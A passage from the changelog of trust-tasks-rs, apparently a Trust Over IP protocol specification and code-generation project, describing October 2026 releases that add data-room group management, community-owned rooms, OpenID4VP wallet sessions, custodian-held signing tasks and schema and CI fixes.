    reach the host; rooms/keys/welcome and rooms/keys/open keep one group
    state per member per room.
  - rooms/_shared/0.1/blobs: TransferMode, PartPlan, TransferTarget (additive).



## [0.31.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.31.1...trust-tasks-rs-v0.31.2) — 2026-10-14


### Added

- **vtc**: Community-owned rooms and member offers — vtc/rooms/community/* and vtc/rooms/offers/* ([#768](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/768))

A community hosts rooms its members own, and can now own rooms itself — the
  board's papers, a working group's drafts, a members' library — run from its
  console. Design: verifiable-trust-infrastructure docs/05-design-notes/
  data-rooms-files.md §8.4.

  The community is the owner, and its own VTA is the key holder: the VTA mints
  the room's DID, signs its credentials and holds the community's place in a
  sealed room's group, through the same rooms/owner/* and rooms/keys/* tasks any
  owner's key holder serves. The community holds no room key and no group
  secret.

  Administrators, holding the new vtc.rooms.manage (the owner's authority,
  distinct from hosting's vtc.rooms.admin):
  - vtc/rooms/community/create — the VTA mints, founds the group, issues the
    community's own admin authority; the room is stored only after every
    remote step, so a failure leaves no room behind.
  - vtc/rooms/community/{list,get} — the owner's view, with counts and when the
    community's own authority lapses.
  - vtc/rooms/community/members/{add,remove,list} — add has the VTA issue the
    invitation, membership and authority credentials (never admin) and keeps
    them as an offer; remove advances a sealed room's epoch through the owner's
    group removal and says what removal does not do (no recall; an authority
    credential is honoured until it expires, so open rooms want short expiries).
    members/list is paged and separate from get, because a community library
    can admit the whole community.

  Members, on their own DID (pull-shaped admission: a member's VTA has no
  inbound address):
  - vtc/rooms/offers/list — the caller's offers and the credentials to store with
    their own key holder; never anyone else's.
  - vtc/rooms/offers/accept — on a sealed tier, a KeyPackage in and the Welcome
    out, after the VTA adds the member. A repeat with the same KeyPackage gets the
    same Welcome; an unknown outcome is admissionPending, retried safely because
    the VTA settles a pending admission first.

  Only active members of the community are admitted to its rooms. Step-up and
  consent are described as the intended model, not declared (SPEC §7.3 item 13).
  The owner's record of whom it admitted lives apart from anything the host path
  reads, so invariant I5 and portability hold.

  New shared schema vtc/_shared/0.1/community-room.schema.json. Additive for the
  generated types: new modules only.



### Specifications

- **rooms,vtc**: Rooms/owner/group/remove, and a `rooms` topic on the console's live events (vtc/admin/events 0.2) ([#767](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/767))

rooms/owner/group/remove/0.1 — the last of the owner's group tasks
  (data-rooms-files.md §11). Removal is an epoch advance and nothing else is:
  the key holder drops the member's leaf and advances the room at its host
  with the link and commit, under the caller's `admin` authority. Same
  remote-first rules as group/add as corrected in #766: the advanced state is
  kept durably before the host is contacted, applied only once the host
  accepts, discarded only on a refusal, kept on an unknown outcome and settled
  by the next request through rooms/info. At most one pending advance per room,
  admission or removal. Refuses `ownLeaf` (an owner leaving hands the room on
  with rooms/owner/transfer). States what removal does not do: no recall of
  what was read, and the authority credential is a separate thing.

  vtc/admin/events {_shared,subscribe,event} 0.2 — the topic set is closed per
  version ("a topic not listed here is a new MINOR version of this
  component"), so the `rooms` topic is a new version rather than an `ext`
  member. `rooms` prompts vtc/rooms/list, vtc/rooms/usage and
  vtc/storage/configs/list, goes to holders of vtc.rooms.admin, carries no
  count, and is hinted when a room is registered or removed or changes
  lifecycle state, when a room's usage or a storage config's held bytes
  crosses 80, 95 or 100 percent of a limit or capacity in either direction,
  and when a storage config is created, changed or changes state — naming
  none of them (data-rooms-files.md §6.3 alerts). subscribe 0.2 allows up to
  seven topics. 0.1 is unchanged; a community serving both answers each at its
  own version.

  Additive for the generated types: new modules; the TypeScript 0.1 modules
  keep exporting `Topic` (the generator now disambiguates the two shared
  definitions internally).

- **rooms**: Group/add keeps a pending admission on an unknown outcome; details schemas for group codes ([#766](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/766))

Corrections to rooms/owner/group/{create,add}/0.1 (drafts, #763), found
  implementing them in the VTA:

  - add, item 5: discard the pending admission only on a refusal. An
    unreachable or silent host is an unknown outcome — it may have accepted —
    and discarding then would leave the owner an epoch behind their own room.
    The pending admission is kept for item 6; hostUnreachable's meaning says so
    instead of "nothing was changed".
  - add, items 2-3: what is kept is the advanced group state with the link,
    commit and Welcome, beside the group the recipient holds, since a
    committer cannot process its own commit later.
  - add, item 6: the host's epoch is read with rooms/info under the caller's
    read authority, from the host the admission was sent to; a host at neither
    epoch has moved on, so discard and refuse epochConflict.
  - detailsSchema for create's alreadyExists (epoch) and add's epochConflict
    (hostEpoch), which the text already promised.
  - create, item 1: the gates on naming the key are issue-membership's, but
    nothing is signed, so a signing quota is not consumed or consulted.

- **rooms**: Rooms/owner/group/{create,add} — the owner's agent founds and grows a sealed room's group; register signs as the owner ([#763](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/763))

* spec(rooms): rooms/owner/group/{create,add} — the owner's agent founds and grows a sealed room's group; register signs as the owner

  A sealed room (`attributed`, `private`) cannot be written to until its MLS
  group exists, and every member reaches the group by a Welcome — except the
  owner, whom nobody can welcome. The member half is specified
  (`rooms/keys/{key-package,welcome,commit}`); the owner half was not, so no
  surface could found a sealed room or admit anyone to one.

  - `rooms/owner/group/create/0.1`: the owner's key holder forms the room's
    group with the owner as its only leaf, at room epoch 1 (the epoch a host
    records at registration). Entitlement: control of the room's signing key,
    as for issuing its credentials. Refuses `alreadyExists` rather than
    replacing a group whose key schedule sealed records depend on.
  - `rooms/owner/group/add/0.1`: the key holder admits a member's KeyPackage,
    advances the room at its host with `rooms/epoch/mint` (link and commit
    included, the caller's `admin` authority presented), and returns the
    Welcome for the caller to deliver with `rooms/keys/welcome` — never
    through the host. Remote first: the pending commit is kept durably, sent,
    and applied only once the host accepts, and reconciled against the host's
    epoch after a crash, since a key holder cannot process its own commit
    from the wire.
  - `rooms/owner/register/0.1` (draft, clarified in place): the key holder
    sends `rooms/create` with `ownerDid` as its issuer, signed with a key of
    that DID it holds, and never as itself; it refuses with `permissionDenied`
    before contacting the host when it holds none. `rooms/create` names the
    Owner as issuer, and a host running a creation policy (a community
    admitting rooms for its members) checks the party asking is the owner it
    names — a registration issued by the agent in another party's name is one
    no host can tell from registering rooms in a stranger's name. No schema
    change beyond the `ownerDid` description.

  Additive for the generated types: two new modules, no change to an
  existing type.



## [0.31.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.31.0...trust-tasks-rs-v0.31.1) — 2026-10-14


### Added

- **vtc**: Verifier identities list — the OpenID4VP verifier's state for administrators ([#761](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/761))

vtc/oid4vp/identities/list/0.1 lets a community's configuration
  administrator read the OpenID4VP verifier identities the community presents
  to swiyu and EUDI wallets, and what stops each from serving one.

  A verifier identity is installed out of band — a DID registered with an
  ecosystem, an access certificate from a registrar, trust statements from a
  registry — and each part expires on its own schedule. A wallet that refuses
  a request object tells the community nothing. Per identity the response
  gives the client identifier wallets see, the DID and signing method, where
  the key is held (cached, or kept by the community's agent), the access
  certificate's subject, issuer and validity, each verifier_info attestation
  with its expiry, whether it is the default, and whether a session could be
  opened on it now. Problems use a fixed vocabulary with error/warning
  severity: invalid key custody, no loaded signer, no link to the agent, a
  missing, not-yet-valid, expired or expiring certificate, a missing identity
  trust statement, an expired or expiring statement; and, community-wide, a
  default identity that is not installed, or no https public URL.

  The response never carries key material, nor the identifier under which the
  agent holds a key.



## [0.31.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.30.2...trust-tasks-rs-v0.31.0) — 2026-10-13


### Specifications

- **vtc**: A vta-account storage config names the account's context as well as its identifier ([#758](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/758))

`StorageAuth`'s `vta-account` variant named only `account`, but a VTA names an
  external account by the context that owns it and its identifier there: the
  `external/credentials/issue` task the community sends requires both. A
  community could only fill the gap from something outside the config, which
  makes a config mean something only on the host that stored it, confines every
  account a community uses to one context, and leaves each implementation to
  fill the gap its own way.

  `vta-account` now requires `context` (`ExternalAccountContextId`, the issue
  task's `AccountContextId` form), and `CredentialState` carries it beside
  `account`. Naming a context grants nothing: the VTA issues only to a consumer
  bound to the account and holding `external-auth-use` in that context.
  `vtc/storage/configs/create` item 5 addresses the account by that pair and
  never by an identifier resolved against a context of the community's own
  choosing; `unknownAccount` on create and update says so. A new invalid
  example covers a missing context.

  Breaking for the generated types: a new required member. No community could
  create a `vta-account` config before this (the one implementation refused
  every kind but `local`), so no stored config lacks it.



## [0.30.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.30.1...trust-tasks-rs-v0.30.2) — 2026-10-13


### Added

- **vta/pcs**: The VTA as hidden-vetting (PCS) engine — applicant and vetter tasks ([#756](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/756))

* feat(vta/pcs): the VTA as hidden-vetting (PCS) engine — applicant and vetter tasks

  A community that runs hidden vetting admits an applicant on a zero-knowledge
  proof that enough distinct eligible vetters vetted them. Every vetter and
  applicant holds a PCS secret key, and until now the member side ran only in a
  client that links the PCS library — so a wallet with no PCS implementation
  (a mobile app) could not take part at all.

  This adds the vta/pcs/* family: the VTA holds the PCS keys and runs every
  member-side operation; the client carries messages and never holds a key.



## [0.30.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.30.0...trust-tasks-rs-v0.30.1) — 2026-10-12


### Added

- **provision/vta**: Add the VTA Farm claim and redeem tasks for the vta-claim trigger-link flow ([#753](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/753))

* feat(provision/vta/claim): add the VTA Farm claim task for the vta-claim trigger-link flow

  The first request of the vta-claim flow (VTI-LNK-110 to 117): a wallet claims a reserved VTA from a Farm with a fresh Ed25519 did:key that becomes the VTA's administrator, and the Farm answers with the VTA DID, the operation and whether it holds the VTA for the claim check. Patterned on auth/oob/claim; bindings regenerated for Rust, TypeScript, Go and Dart.



## [0.30.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.29.0...trust-tasks-rs-v0.30.0) — 2026-10-11


### Specifications

- **rooms**: Rooms/info and rooms/usage require a proof, like every other rooms/* task ([#750](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/750))

Both said a proof was RECOMMENDED, on the reasoning that the room-issued chain
  is "bound to whoever the host authenticated". A room operation carries no
  session, so the only party a host can authenticate is the proof's signer. The
  chain's leaf must be that party. Without a proof there is nobody to bind it
  to, and the presentation becomes a bearer token. Every other rooms/* task
  already requires a proof for this reason. A host implementing the chain rule
  refuses an unsigned info or usage request anyway, so the RECOMMENDED was
  already unworkable.

  Breaking for a producer that sent these unsigned. Both specs are drafts.



## [0.29.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.28.1...trust-tasks-rs-v0.29.0) — 2026-10-11


### Added

- **keys**: Sign-jws and sign-csr — protocol signatures from a VTA-held key ([#749](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/749))

A custodian that hardens keys/sign frames every payload under its own
  opaque signing domain (vti.vta.opaque-signing.v1 || 0x00 || payload), so
  nothing signed there verifies as a protocol signature. That is the point
  of the hardening, and it also means nobody can obtain a usable JWS or a
  certificate request for a custodian-held key. A community server acting
  as an OpenID4VP verifier for swiyu and EUDI wallets needs both: a signed
  request object (typ oauth-authz-req+jwt) and proof-of-possession JWTs,
  and a PKCS#10 request to obtain an EUDI relying-party access certificate.

  Two narrow tasks where the custodian builds the protocol bytes itself, so
  the key stays custodian-held and the custodian signs only what it built:

  - keys/sign-jws/0.1: the producer sends header members and a payload
    (a JSON object, or payloadBase64Url); the custodian sets alg from the
    key type (EdDSA, ES256, ES256K, ML-DSA-44/65), refuses alg, crit, b64,
    jwk, jku and x5u, checks an x5c leaf against the key, serialises both
    halves with RFC 8785 and signs the bare JWS signing input. Audited by a
    digest of the signing input, never the payload.
  - keys/sign-csr/0.1: the producer names the subject as ordered typed
    attributes from a closed set and optional subject alternative names;
    the custodian builds the CertificationRequestInfo from those and the
    key's own public key (P-256 with ecdsa-with-SHA256, or Ed25519) and
    returns the PEM request with the key's multibase public key. No
    extension but subjectAltName is ever requested.

  Registers the signJws and signCsr device capabilities (sign-jws and
  sign-csr in 0.1). A custodian must not require sign for either; one that
  frames keys/sign under its own domain should not accept sign in their
  place, since its sign grant cannot yield a JWS or CSR.

  Bindings regenerated (Rust, TS, Go, Dart); no version bumps.

  Refs OpenVTC/verifiable-trust-infrastructure#1988



## [0.28.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.28.0...trust-tasks-rs-v0.28.1) — 2026-10-11


### Added

- **vtc**: Wallet presentation sessions for a join — start and status ([#745](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/745))

A VTC is becoming an OpenID4VP 1.0 verifier so that a swiyu or EUDI wallet
  can present an SD-JWT VC as evidence for a community join. Such a wallet has
  no DID agent: it cannot sign a Trust Task or receive a pushed document, and
  speaks only OpenID4VP over HTTPS.

  vtc/join-requests/wallet-session/start/0.1 lets the applicant, who does sign
  Trust Tasks, begin that exchange on the wallet's behalf. It opens a
  short-lived session bound to the proof signer, to one criterion version
  (named by the manifest's requirementsDigest, as submit/0.3 names it) and
  optionally to an existing join request, and returns the wallet invocation
  URI, the prefixed client_id the key-binding JWT will name, and the
  criterion's published DCQL query unchanged. The wallet-facing request_uri
  (signed JAR, RFC 9101) and response_uri (direct_post.jwt) are OpenID4VP's
  wire and outside the task.

  vtc/join-requests/wallet-session/status/0.1 lets the applicant read the
  outcome: the session state, and once presented, whether the query was
  satisfied, the holder key and which credentials were presented — never
  claim values — or, when refused, why. Only the applicant who began the
  session can read it.

  The wallet's presentation becomes evidence on the applicant's join, never
  the applicant's identity: the holder key is recorded beside the applicant
  DID, not instead of it.

  Companion specification change: trustoverip/dtgwg-vti-spec#60
  (foreign-protocol interfaces, VTI-OPS-095–099; VTI-CRD-024/025).
  Tracking: OpenVTC/verifiable-trust-infrastructure#1988.



## [0.28.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.8...trust-tasks-rs-v0.28.0) — 2026-10-11


### Added

- **rs**: Declared error codes carry their detailsSchema, and a titled variant no longer generates doctests ([#742](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/742))

Two trust-tasks-codegen defects found while implementing rooms/keys/file-key
  and external/* against the generated types.

  DeclaredErrorCode gains `details_schema: Option<&'static str>`: the JSON
  Schema a specification declares for an error's `details` (SPEC §7.3 item 9),
  or None. A `$ref` into a shared schema file is resolved and carried inline,
  with the same resolver PAYLOAD_SCHEMA uses, so the text compiles with no base
  URI. With the `validate` feature, `DeclaredErrorCode::check_details` checks a
  `details` value against it. An emitter previously had to hand-copy the schema
  to test what it sends, and the copy drifted silently when the specification
  changed. The struct is #[non_exhaustive], so adding the field is not breaking.

  check-bindings now compares each code's details_schema with the front matter
  (shared-file refs inlined, as the registry publishes them), refuses Some where
  none is declared and None where one is, and compiles every one with ajv: all
  195 agree.

  The doc fix: typify documents an enum variant as "{title}\n\n{description}",
  so a titled inline oneOf branch got a two-paragraph doc that no schema
  contained. Printed as /**…*/ with its first line flush against the opener,
  rustdoc read the second paragraph as an indented code block and compiled it as
  a doctest; titling the AccountSettings branches of external/_shared broke 77.
  The description-only pre-pass could not see text typify assembles itself, so
  it is replaced by a pass over every #[doc] attribute typify emits, which starts
  a multi-paragraph doc on its own line. Verified by titling those branches: 77
  failures before, none after. The regenerated tree differs only in the doc-
  embedded schemas, which no longer carry the stray leading "\n" the old pass
  wrote into `description`.



### Specifications

- **rooms**: An unauthorized room request is refused with the standard permissionDenied ([#743](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/743))

Thirteen rooms specifications (create, epoch/{commits,mint,prune},
  keys/open, keys/present 0.1 and 0.2, owner/{claim,transfer},
  records/{curate,get,list,put} 0.1) declared a task-specific
  `<slug>:notAuthorized` for a failure the framework already names: an
  authorization refusal is the standard `permissionDenied` (SPEC §7.2, §8.3).
  The extended code shadowed it, so a consumer switching on
  `permissionDenied` never matched it, and a party that did not recognise it
  degraded it to `taskFailed` (§8.5), a worse signal than the code it
  duplicated. The later rooms specifications (records/put 0.2 onward) already
  use the standard code, as the reference room host does for every version.

  Each withdrawn declaration's condition is kept as one sentence at the end of
  the specification's Conformance section, naming `permissionDenied`. Same
  correction as `vta/app-state:permissionDenied` in 0.11.3.

  Breaking for trust-tasks-rs: the thirteen `error_codes::NOT_AUTHORIZED`
  constants are removed from the generated rooms modules. A consumer emitting
  one should emit `StandardCode::PermissionDenied` instead.



## [0.27.8](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.7...trust-tasks-rs-v0.27.8) — 2026-10-10


### Added

- **external**: VTA external accounts — management, credential issuance and Sui signing ([#740](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/740))

* feat(external): VTA external accounts — management, credential issuance and Sui signing

  Adds the external/* family: external/accounts/{list,get,create,update,secret/set,bindings/grant,bindings/revoke,setup,probe,keys/rotate,suspend,resume,archive,restore,delete}/0.1, external/credentials/issue/0.1 and external/sign/0.1, with shared shapes and family conventions in external/_shared/0.1.

  A key custodian holds an identity at a third party and never releases its key or secret. Integrations bound to the account get short-lived credentials the custodian obtained and downscoped itself, sealed to the caller, or signatures over Sui transactions the custodian decoded and checked against an allow-list. Every model pins the custodian's verification material at the provider, so none needs the custodian to be reachable from the internet; plain OIDC discovery federation is excluded for that reason.

- **rooms**: Files in data rooms, and VTC room storage administration ([#739](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/739))

* spec(rooms): shared file and blob types

- **auth/oob**: Add the auth/oob out-of-band sign-in Trust Task family ([#738](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/738))

* feat(auth/oob): add the auth/oob out-of-band sign-in family

  Eight Trust Task specifications for out-of-band sign-in started by a
  trigger link: request, claim, prove, identify, respond, grant, redeem
  and cancel, with a shared auth/oob/_shared/0.1 component (closed
  purpose and mode lists, handle, key, number, origin, requester), the
  family conventions, and the binding note defining the sign-in trigger
  link (VTI-LNK) in place of the trusttasks://oob scheme.



## [0.27.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.6...trust-tasks-rs-v0.27.7) — 2026-10-05


### Specifications

- **vtc/vetting**: A drip tick is a time window, and publish refuses a changed signer or a second criterion ([#734](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/734))

* spec(vtc/vetting): a drip tick is a time window, and publish refuses a changed signer or a second criterion

  Three holes in hidden vetting's community half, all draft edits in place
  (SPEC §5.2):

  - pcs-tokens/0.1: `tick` was the vetter's own schedule counter, so "once per
    tick" bounded nothing — a vetter could draw tick 1, 2, 3 … in the same
    minute, and the drip, whose purpose is the velocity cap, was unbounded.
    A tick is now a window: tick `t` (t ≥ 0) of a label is
    [start + t·tickLength, start + (t+1)·tickLength), where a label starts at
    00:00:00Z on the first day of its month (`token/<YYYY-MM>`) or on the
    event's `startDate` (`token/event/<id>`). A tick that has not begun is
    refused with the new `pcs-tokens:tickNotYet` (retryable); a begun, unserved
    tick stays drawable once (catch-up), so a member draws at most dripPerTick
    × ticks begun. Zero-based because the schema's `minimum` is 0, which keeps
    the generated `tick: u64` unchanged.
  - hidden/publish/0.1:
    - `tickLength` (ISO 8601 days/hours, at least PT1H, default P3D) in the
      payload, and required in `stored` and `published`; a configuration stored
      before it existed reads as P3D.
    - `signerChanged`: stored keys that differ from what the current signer
      derives are refused rather than silently replaced (every enrolled vetter's
      credential would stop verifying). Re-keying is the explicit
      withdraw-then-publish, under a new period.
    - `otherCriterion`: hidden vetting runs on at most one criterion, because
      enrolment, the drip and the challenge are served from one configuration.
  - hidden/show/0.1: `stored` and `published` carry `tickLength`.

  Bindings regenerated (Rust, TS, Go, Dart).



## [0.27.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.5...trust-tasks-rs-v0.27.6) — 2026-10-05


### Added

- **keys/sign-sshsig**: SSHSIG signing without exporting the key ([#732](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/732))

* feat(keys/sign-sshsig): SSHSIG signing without exporting the key

  git's SSH commit signing (gpg.format = ssh) calls a gpg.ssh.program to
  produce an SSHSIG signature. A producer whose key lives with a custodian
  today has to take the key out with keys/export-secret to do that, and
  keys/sign cannot stand in: since the opaque-signing hardening a custodian
  frames caller bytes under its own domain tag, so the signature never
  verifies as SSHSIG — which is the point of that hardening.

  keys/sign-sshsig/0.1 takes a digest, a namespace and a hash algorithm.
  The custodian builds the PROTOCOL.sshsig signed data itself and signs
  that, so every signature begins with the SSHSIG magic and is usable as
  nothing else. The message never travels; the key never leaves. EdDSA and
  ES256 only — the key types SSHSIG defines a signature for.

  Registers the signSshsig device capability (sign-sshsig in 0.1) beside
  sign: a custodian must not require the general oracle for this task, and
  may restrict namespaces and rate.

  Bindings regenerated (Rust, TS, Go, Dart); no version bumps.



## [0.27.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.4...trust-tasks-rs-v0.27.5) — 2026-10-05


### Added

- **vtc**: Hidden vetting can be read and withdrawn, and an event approver names themselves ([#729](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/729))

Hidden-vetter admission had an on switch (vtc/vetting/hidden/publish/0.1)
  and no way to turn it off or to see what was in force.

  - vtc/vetting/hidden/withdraw/0.1: an administrator removes one criterion's
    hidden-vetting parameters and republishes its manifest entry without them.
    The criterion's named vetting is untouched. Idempotent: a criterion with
    none answers withdrawn: false, not an error. Enrolment rows and the
    spent-token ledger are not deleted, and republishing later derives the
    same keys.
  - vtc/vetting/hidden/show/0.1: an administrator reads the stored
    configuration (events' approvedBy and graceDays included, which the
    manifest omits), the published configuration, the current digest, and
    counts only: enrolled vetters per live class label, and per event its
    groupSize against groupFloor with derived approved/live. The community
    MUST NOT disclose which members enrolled or asked. This is the companion
    read publish/0.1 anticipated: because publish replaces events wholesale,
    re-publishing from the manifest un-approves live events.
  - vtc/vetting/hidden/publish/0.1 (draft, edited in place): an approvedBy
    that is new or changed must name the publishing signer's principal
    (approverNotSigner); an unchanged stored value may be re-sent by any
    administrator so a re-publish keeps approvals; an approver who asked to
    vet at the event is refused (approverInEvent). Publish and withdraw
    SHOULD be audited with who, which criterion and the deltas, never a
    reason.

  Rust, TypeScript, Go and Dart bindings regenerated.



## [0.27.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.3...trust-tasks-rs-v0.27.4) — 2026-10-03


### Added

- **git-ns**: Job/list 0.2 lists closePullRequest jobs ([#727](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/727))

git-ns/bridge/job/0.5 added the closePullRequest kind, but job/list 0.1's
  JobKind is a closed response enum of the seven 0.4 kinds, so a VTC could not
  list those jobs to a strict consumer. 0.2 adds closePullRequest to JobKind and
  an optional row member `number` (the pull request closed; requires `repo`).
  The request is unchanged. Regenerated Rust, TS, Go and Dart bindings.



## [0.27.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.2...trust-tasks-rs-v0.27.3) — 2026-10-03


### Added

- **git-ns**: Bridge event 0.4 pullRequestOpened and job 0.5 closePullRequest ([#723](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/723))

A VTC community can restrict who may open pull requests on its governed
  repositories. The bridge reports each pull request opened or reopened
  (git-ns/bridge/event 0.4, new pullRequestOpened variant); when the VTC's
  pull-request policy does not allow the author, it sends the bridge a
  closePullRequest job (git-ns/bridge/job 0.5), which posts the community's
  message as a comment and closes the pull request, idempotently.

  Owners, maintainers and the bridge are always allowed; a reopen by an
  owner or maintainer is an override. The gate is hygiene, not the merge
  gate: the required commit-trust check remains the security control.

  Regenerated Rust, TypeScript, Go and Dart bindings.



## [0.27.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.1...trust-tasks-rs-v0.27.2) — 2026-10-03


### Added

- **vtc**: Live admin console events — a hint-only subscription ([#721](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/721))

Adds vtc/admin/events/subscribe/0.1 and vtc/admin/events/event/0.1, and
  the HTTPS binding 0.3 that carries them.

  A console opens one live channel per session with a signed subscribe
  naming the topics it renders (actions, acknowledgements, joinRequests,
  members, singleAdminMode, config). The community answers with the
  #response as the first document on a stream, then sends event documents
  that are hints only: a topic, a time, a resume token, and for the badge
  topics the caller's count. A hint MUST NOT carry record data, record
  identifiers or personal data; the console re-fetches through the
  existing signed reads, so authorization stays on every read and the
  stream can neither leak a record nor grant a read. Each topic is sent
  only to a caller who could perform its read, checked per hint; a
  shrinking topic set ends the stream rather than silently narrowing it.
  Resumption is in-band (`since`), an unknown token is never an error,
  and the console must show live/offline from a signal that can go false
  (heartbeat interval in the response). Polling stays the fallback.

  HTTPS binding 0.2 said it defined no streaming variant, so 0.3 adds
  §2.1 streamed responses: Accept: text/event-stream on the ordinary
  POST; refusals stay JSON and never open a stream; the #response is the
  first SSE event; one complete document per single data: line, no
  event: field; SSE id carries the task's resume token; heartbeats are
  SSE comments; resumption is in-band only, with Last-Event-ID a
  cross-check (mismatch is malformedRequest); either side may close, a
  close is not cancellation, no error is sent after the #response, and a
  stream ends no later than the bearer credential that opened it. Native
  EventSource reconnection (a bodiless GET) is deliberately not offered:
  every (re)connection is a freshly signed request. Registered in
  website/assets/bindings.js. No framework change was needed.



## [0.27.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.27.0...trust-tasks-rs-v0.27.1) — 2026-10-03


### Added

- **vtc**: Cooling-off actions, a reduction-pending notice and an offline-write record type ([#719](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/719))

Three gaps the VTC implementation (OpenVTC/verifiable-trust-infrastructure#1920)
  found in the vtc/admin/actions family.

  vtc/admin/actions/_shared/0.2 adds the cooling-off action. A removal of an
  administrator with no third party to consent is parked for a cooling-off
  period and lands by itself unless its requester cancels. 0.1 could only say
  that by omitting threshold and expiresAt against its own prose and carrying
  the landing time in ext. 0.2 adds category coolingOff, landsAt (when it lands),
  cancellableBy (requester), closedReason landedAfterCoolingOff, and callerRole
  subject, so the administrator being removed can see the action. list, show,
  cancel and acknowledge 0.2 re-point at _shared 0.2; their request payloads
  and error codes are unchanged.

  vtc/members/authority-reduction-pending-notice/0.1 tells the subject that a
  reduction is cooling off, before it lands. The subject cannot block it,
  because a veto held by the subject would protect a compromised subject. One-way,
  proof REQUIRED.

  vtc/operator/offline-write/0.1 is a record type, never sent. An acknowledge
  action for an operator's offline write (vtc admin emergency-bootstrap and its
  siblings) names it as typeUri and carries the record as payload. Before, there
  was no Type URI to name, because those commands are not Trust Tasks.
  sideEffects none. It follows the registry's existing never-sent-on-its-own
  documents (auth/step-up/approver/attest, auth/signing-key/authorize).



## [0.27.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.26.3...trust-tasks-rs-v0.27.0) — 2026-10-03


### Build & CI

- Faster Rust CI and releases — parallel jobs, a lighter test build, verify on the Release PR ([#716](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/716))

The Rust test job (10-19 min) gated every PR and release-plz's publish
  (16-18 min) gated every release. Nearly all of both was compiling the
  46 MB generated trust-tasks-rs, again and again.

  - trust-tasks-codegen moves the per-spec conformance tests out of each
    generated module into one generated integration test,
    trust-tasks-rs/tests/conformance/, and leaves every family but `acl`
    out of the crate's cfg(test) build. The unit-test harness no longer
    compiles a second copy of the whole tree. The validate test build
    went from 63s to 23s locally, peak RSS 9.0 GB to 4.3 GB. All 1558
    generated tests and 126 unit tests still run.
  - rust.yml runs workspace tests, validate tests and cargo doc as three
    parallel jobs, and clippy's two feature sets as a matrix.
  - release-plz publishes with publish_no_verify. The verify build moves to
    a new package-workspace job on the Release PR (cargo package
    --workspace, with unpublished siblings from the local registry
    overlay), so a tarball that cannot compile now blocks the merge
    instead of failing partway through an irreversible upload.
  - rust-cache saves from main only. PR saves were 1 GB duplicates of
    main's key and had filled the 10 GB cache quota.
  - PR workflows cancel superseded runs.
  - The codegen drift check now also catches untracked generated files.



### Specifications

- **git-ns**: Activity/list 0.1 declares the `source` its ActivityItem requires ([#718](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/718))

`$defs/ActivityItem` listed `source` in `required` but defined no `source`
  property, under `additionalProperties: false`. No item could validate, so no
  non-empty `git-ns/activity/list/0.1#response` could either: a consumer that
  validates rejected every conforming response. The `Source` enum (`audit` |
  `job`) was defined in `$defs` but never referenced. The spec prose, its
  examples and the one implementation (the VTC) all carry `source`; only the
  schema lost it. The property now references `#/$defs/Source`.

  The spec is a draft and the change makes the schema accept the wire its prose
  and implementation already use, so it is edited in place (SPEC §5.2).

  The registry's unsatisfiable-schema lint (added after
  `provision/integration/0.3`, #326) checked only the root and
  `$defs.Response`, so an item definition reached through `Response.items`
  went unseen. It now walks every subschema closed by
  `additionalProperties: false`; against main it reports exactly this defect
  and nothing else.

  Breaking for Rust: the generated `ActivityItem.source` was an untyped
  `serde_json::Value` (the codegen's fallback for a required member with no
  schema) and is now the generated `Source` enum. Go and Dart gain a typed
  `source` field; TypeScript gains it on the interface and the embedded schema.

  Reported by the VTA browser plugin's schema-satisfiability test against
  @openvtc/trust-tasks 0.22.7.



## [0.26.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.26.2...trust-tasks-rs-v0.26.3) — 2026-10-02


### Added

